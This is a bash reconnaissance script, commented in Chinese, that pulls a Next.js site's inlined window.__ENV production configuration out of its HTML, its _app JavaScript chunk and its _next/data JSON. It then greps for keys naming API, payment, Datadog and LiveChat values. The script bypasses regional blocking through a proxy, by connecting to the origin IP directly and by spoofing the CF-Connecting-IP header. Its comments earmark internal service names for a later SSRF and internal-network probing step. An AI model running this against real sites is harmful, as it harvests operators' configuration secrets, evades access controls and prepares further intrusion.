#!/usr/bin/env bash
# Next.js pages 路由：从 _app chunk / SSR HTML / _next/data 中提取内联 window.__ENV 生产配置
# 用法:
#   HOST=www.example.com ./nextjs_window_env_leak.sh
#   HOST=www.example.com ROUTE=/cs/join PROXY=http://<proxy_ip>:3128 ./nextjs_window_env_leak.sh
#   HOST=www.example.com RESOLVE=www.example.com:443:<origin_ip> CFIP=<allowed_region_ip> ./nextjs_window_env_leak.sh
# 说明: 出口必须来自目标允许的地域，否则拿到的是 /BLOCKIP 拦截页。
set -u
HOST="${HOST:?need HOST}"
SCHEME="${SCHEME:-https}"
ROUTE="${ROUTE:-/}"
PROXY="${PROXY:-}"
RESOLVE="${RESOLVE:-}"
CFIP="${CFIP:-}"
OUT="${OUT:-out}"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
mkdir -p "$OUT"

CURL=(curl -sk --max-time 40 -A "$UA")
[ -n "$PROXY" ]   && CURL+=(-x "$PROXY")
[ -n "$RESOLVE" ] && CURL+=(--resolve "$RESOLVE")
[ -n "$CFIP" ]    && CURL+=(-H "CF-Connecting-IP: $CFIP")

BASE="$SCHEME://$HOST"
echo "[*] GET $BASE$ROUTE"
"${CURL[@]}" -o "$OUT/page.html" -D "$OUT/page.hdr" -w '  http=%{http_code} size=%{size_download}\n' "$BASE$ROUTE"

if grep -qiE '^location: .*/BLOCKIP/' "$OUT/page.hdr"; then
  echo "[!] 地域拦截：307 -> /BLOCKIP/  —— 换允许区域出口（PROXY=...）或 RESOLVE+CFIP 打源站"
  exit 2
fi

echo "[*] 从 HTML 里定位 _app chunk 与 _next/data buildId"
JS=$(grep -oE '/_next/static/chunks/pages/_app-[0-9a-f]+\.js' "$OUT/page.html" | head -1)
BID=$(grep -oE '/_next/data/[A-Za-z0-9_-]+/' "$OUT/page.html" | head -1 | cut -d/ -f3)
echo "  app_chunk=${JS:-none}  buildId=${BID:-none}"

JS="${JS:-/_next/static/chunks/pages/_app.js}"
echo "[*] GET $BASE$JS"
"${CURL[@]}" -o "$OUT/app.js" -w '  http=%{http_code} size=%{size_download}\n' "$BASE$JS"

echo "[*] 三处一把抓 window.__ENV"
for f in "$OUT/page.html" "$OUT/app.js"; do
  [ -s "$f" ] || continue
  if grep -q 'window\.__ENV' "$f"; then
    echo "  --- hit in $f ---"
    grep -o 'window\.__ENV *= *{[^}]*}' "$f" | head -1
  fi
done
if [ -n "${BID:-}" ]; then
  R="${ROUTE#/}"; R="${R%/}"
  DATA_URL="$BASE/_next/data/$BID/${R}.json"
  echo "[*] GET $DATA_URL"
  "${CURL[@]}" -o "$OUT/route.json" -w '  http=%{http_code} size=%{size_download}\n' "$DATA_URL"
  grep -o 'window\.__ENV *= *{[^}]*}' "$OUT/route.json" | head -1
fi

echo
echo "[*] 摘要（按语义挑出真正敏感项）"
grep -ohE '"(ENV_|API|PAYMENT|STATIC|ERROR|DATADOG|SITE|FILE|REFERER|LIVE)[A-Z0-9_]*" *: *"[^"]*"' "$OUT"/*.js "$OUT"/*.html "$OUT"/*.json 2>/dev/null | sort -u
echo
echo "[!] Datadog clientToken / LiveChat license / SITE_ID 等入库前脱敏成 <REDACTED>"
echo "[!] 形如 http://<svc>.api:80 的值 = 集群内 Service 名，留给 SSRF / 内网探测环节"